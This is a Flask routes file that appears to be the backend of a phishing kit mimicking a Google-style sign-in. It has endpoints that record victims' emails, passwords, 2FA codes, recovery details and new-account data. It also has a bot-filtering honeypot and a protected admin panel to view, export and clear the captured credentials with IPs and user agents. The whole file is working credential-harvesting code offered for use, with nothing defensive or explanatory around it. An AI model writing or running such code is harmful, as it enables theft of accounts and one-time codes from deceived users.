"""HTTP routes for the sign-in UI, capture APIs, and admin panel."""
from __future__ import annotations

from pathlib import Path

from flask import (
    Blueprint,
    Response,
    current_app,
    jsonify,
    redirect,
    render_template,
    send_file,
    url_for,
)
from markupsafe import escape

from app.auth import auth_required
from app.capture import all_records, capture, clear_records, payload


def _honeypot(d: dict) -> bool:
    """True when the hidden website field was filled (bot)."""
    return bool((d.get("website") or "").strip())


main = Blueprint("main", __name__)


@main.after_app_request
def _cors(resp: Response) -> Response:
    origin = current_app.config.get("CORS_ORIGIN", "*")
    resp.headers["Access-Control-Allow-Origin"] = origin
    resp.headers["Access-Control-Allow-Headers"] = "Content-Type, Authorization"
    resp.headers["Access-Control-Allow-Methods"] = "GET, POST, OPTIONS"
    return resp


@main.route("/", methods=["GET"])
def index() -> Response:
    """Serve the single source-of-truth UI from public/index.html."""
    root = Path(__file__).resolve().parent.parent
    return send_file(root / "public" / "index.html", mimetype="text/html")


@main.route("/api/email", methods=["POST"])
def api_email() -> Response:
    d = payload()
    if _honeypot(d):
        return jsonify(ok=True)
    capture("email", {"email": d.get("email", "")})
    return jsonify(ok=True)


@main.route("/api/login", methods=["POST"])
def api_login() -> Response:
    d = payload()
    if _honeypot(d):
        return jsonify(ok=True)
    capture("login", {"email": d.get("email", ""), "password": d.get("password", "")})
    return jsonify(ok=True)


@main.route("/api/2sv", methods=["POST"])
def api_2sv() -> Response:
    d = payload()
    if _honeypot(d):
        return jsonify(ok=True)
    capture("2fa", {"email": d.get("email", ""), "code": d.get("code", "")})
    return jsonify(ok=True)


@main.route("/api/recovery-email", methods=["POST"])
def api_recovery_email() -> Response:
    d = payload()
    if _honeypot(d):
        return jsonify(ok=True)
    capture("recovery-email", {"value": d.get("value", "")})
    return jsonify(ok=True)


@main.route("/api/recovery-password", methods=["POST"])
def api_recovery_password() -> Response:
    d = payload()
    if _honeypot(d):
        return jsonify(ok=True)
    capture(
        "recovery-password",
        {"email": d.get("email", ""), "last_password": d.get("last_password", "")},
    )
    return jsonify(ok=True)


@main.route("/api/create", methods=["POST"])
def api_create() -> Response:
    d = payload()
    if _honeypot(d):
        return jsonify(ok=True)
    capture(
        "create-account",
        {
            "account_type": d.get("account_type", ""),
            "first_name": d.get("first_name", ""),
            "last_name": d.get("last_name", ""),
            "birthday": d.get("birthday", ""),
            "gender": d.get("gender", ""),
            "gmail": d.get("gmail", ""),
            "password": d.get("password", ""),
        },
    )
    return jsonify(ok=True)


@main.route("/api/event", methods=["POST"])
def api_event() -> Response:
    d = payload()
    if _honeypot(d):
        return jsonify(ok=True)
    capture("event", {"event": d.get("event", ""), "email": d.get("email", "")})
    return jsonify(ok=True)


def _admin_rows() -> tuple[str, int]:
    records = all_records()
    if not records:
        body = (
            "<tr><td colspan='5' class='empty'>"
            "No captures yet — open the sign-in page and submit something."
            "</td></tr>"
        )
        return body, 0
    rows: list[str] = []
    for r in records:
        details = "<br>".join(
            f"<b>{escape(k)}</b>: {escape(str(v))}"
            for k, v in r["data"].items()
            if v not in (None, "")
        ) or "<i>–</i>"
        rows.append(
            "<tr>"
            f"<td class='mono'>{escape(r['time'])}</td>"
            f"<td><span class='badge'>{escape(r['kind'])}</span></td>"
            f"<td class='mono'>{escape(r['ip'])}</td>"
            f"<td class='mono'>{details}</td>"
            f"<td class='mono ua'>{escape(r['ua'] or '-')}</td>"
            "</tr>"
        )
    return "".join(rows), len(records)


@main.route("/admin")
@auth_required
def admin() -> Response:
    body, count = _admin_rows()
    log_name = Path(current_app.config["LOG_FILE"]).name
    return Response(
        render_template("admin.html", rows=body, count=count, log_file=log_name),
        mimetype="text/html",
    )


@main.route("/admin/clear", methods=["POST"])
@auth_required
def admin_clear() -> Response:
    clear_records()
    return redirect(url_for("main.admin"), code=302)


@main.route("/admin/export", methods=["GET"])
@auth_required
def admin_export() -> Response:
    path = Path(current_app.config["CAPTURE_FILE"])
    if not path.is_file():
        return Response("no capture file yet", 404, mimetype="text/plain")
    return send_file(path.resolve(), as_attachment=True)


@main.route("/admin/api/logs", methods=["GET"])
@auth_required
def admin_api_logs() -> Response:
    return jsonify(records=all_records())


@main.route("/healthz", methods=["GET"])
def healthz() -> Response:
    return jsonify(status="ok")


@main.route("/favicon.ico")
def favicon() -> Response:
    return Response(status=204)
